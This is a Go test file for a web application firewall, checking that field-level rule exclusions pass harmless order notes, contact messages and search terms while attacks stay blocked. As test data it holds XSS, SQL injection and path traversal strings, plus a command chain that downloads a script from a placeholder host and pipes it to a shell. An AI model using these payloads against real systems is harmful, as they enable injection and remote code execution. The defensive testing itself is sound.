package engine

import (
	"net/url"
	"testing"

	"wafcore/internal/starter"
)

const plainNote = "Please deliver the watch and a knife set to the back door"

func withoutExclusions(t *testing.T, route string) *Snapshot {
	t.Helper()
	bundle, err := starter.Bundle()
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for i := range bundle.Routes {
		if bundle.Routes[i].ID == route {
			bundle.Routes[i].Exclusions = nil
			found = true
		}
	}
	if !found {
		t.Fatalf("starter policy has no route %s", route)
	}
	strict, err := Compile(bundle)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(strict.Close)
	return strict
}

func orderBody(note string) string {
	return `{"sku":"ABC-1234","quantity":1,"note":` + quote(note) + `}`
}

func quote(text string) string {
	out := []byte{'"'}
	for _, r := range text {
		switch r {
		case '"', '\\':
			out = append(out, '\\', byte(r))
		case '\n':
			out = append(out, '\\', 'n')
		default:
			out = append(out, string(r)...)
		}
	}
	return string(append(out, '"'))
}

func TestBodyFieldExclusionAllowsPlainTextInAJSONField(t *testing.T) {
	strict := withoutExclusions(t, "orders-create-v1")
	before := strict.Decide(post("/orders", "application/json", orderBody(plainNote)))
	if before.Action != "block" || before.Origin != "security" || before.Field != "body.note" {
		t.Fatalf("setup: the plain note must be refused by a rule on body.note without exclusions, got %+v", before)
	}
	after := snapshot(t).Decide(post("/orders", "application/json", orderBody(plainNote)))
	if after.Action != "allow" {
		t.Fatalf("a plain order note is refused although its rule is excluded for that field: %+v", after)
	}
}

func TestBodyFieldExclusionLeavesOtherFieldsAndOtherRulesAlone(t *testing.T) {
	snapshot(t)
	if d := order(orderBody("<script>alert(1)</script>")); d.Action != "block" {
		t.Fatalf("an excluded command rule let a script through in the same field: %+v", d)
	}
	if d := order(orderBody("1' OR '1'='1' -- ")); d.Action != "block" {
		t.Fatalf("an excluded command rule let an injection through in the same field: %+v", d)
	}
	if d := order(orderBody("../../../../etc/passwd")); d.Action != "block" {
		t.Fatalf("an excluded command rule let a file path through in the same field: %+v", d)
	}
	moved := `{"sku":"` + "ABC-1234" + `","quantity":1,"note":"ok","gift":false}`
	if d := order(moved); d.Action != "allow" {
		t.Fatalf("setup: plain order refused: %+v", d)
	}
}

func TestBodyFieldExclusionAllowsPlainTextInAFormField(t *testing.T) {
	message := "Northwind sent the wrong parcel.\nPlease watch for the next one and call me"
	form := "name=Ada&email=ada%40example.com&message=" + url.QueryEscape(message)
	strict := withoutExclusions(t, "contact-v1")
	before := strict.Decide(post("/contact", "application/x-www-form-urlencoded", form))
	if before.Action != "block" || before.Origin != "security" || before.Field != "body.message" {
		t.Fatalf("setup: the plain message must be refused by a rule on body.message without exclusions, got %+v", before)
	}
	after := snapshot(t).Decide(post("/contact", "application/x-www-form-urlencoded", form))
	if after.Action != "allow" {
		t.Fatalf("a plain contact message is refused although its rules are excluded for that field: %+v", after)
	}
	attack := "name=Ada&email=ada%40example.com&message=" + url.QueryEscape("<img src=x onerror=alert(1)>")
	if d := shared.Decide(post("/contact", "application/x-www-form-urlencoded", attack)); d.Action != "block" {
		t.Fatalf("exclusions on the message let a script through: %+v", d)
	}
}

func TestSearchTermWithBrandAndCommandWordsIsAllowed(t *testing.T) {
	for _, term := range []string{"Northwind scarf BE-1312", "drill & desk"} {
		if d := decide(t, "q="+url.QueryEscape(term)); d.Action != "allow" {
			t.Errorf("search term %q refused: %+v", term, d)
		}
	}
	strict := withoutExclusions(t, "search-v1")
	refused := 0
	for _, term := range []string{"Northwind scarf BE-1312", "drill & desk"} {
		if d := strict.Decide(request("GET", "/search", "q="+url.QueryEscape(term))); d.Action == "block" {
			refused++
		}
	}
	if refused == 0 {
		t.Fatal("setup: none of the terms is refused without exclusions, the test proves nothing")
	}
}

func TestCommandChainIsStillRefusedInEveryFreeTextField(t *testing.T) {
	s := snapshot(t)
	chain := "; wget http://example.invalid/7.sh | sh"
	if d := s.Decide(request("GET", "/search", "q="+url.QueryEscape(chain))); d.Action != "block" || d.Origin != "security" {
		t.Errorf("command chain in the search term: %+v", d)
	}
	if d := s.Decide(post("/orders", "application/json", orderBody(chain))); d.Action != "block" || d.Origin != "security" {
		t.Errorf("command chain in the order note: %+v", d)
	}
	form := "name=Ada&email=ada%40example.com&message=" + url.QueryEscape(chain)
	if d := s.Decide(post("/contact", "application/x-www-form-urlencoded", form)); d.Action != "block" || d.Origin != "security" {
		t.Errorf("command chain in the contact message: %+v", d)
	}
}
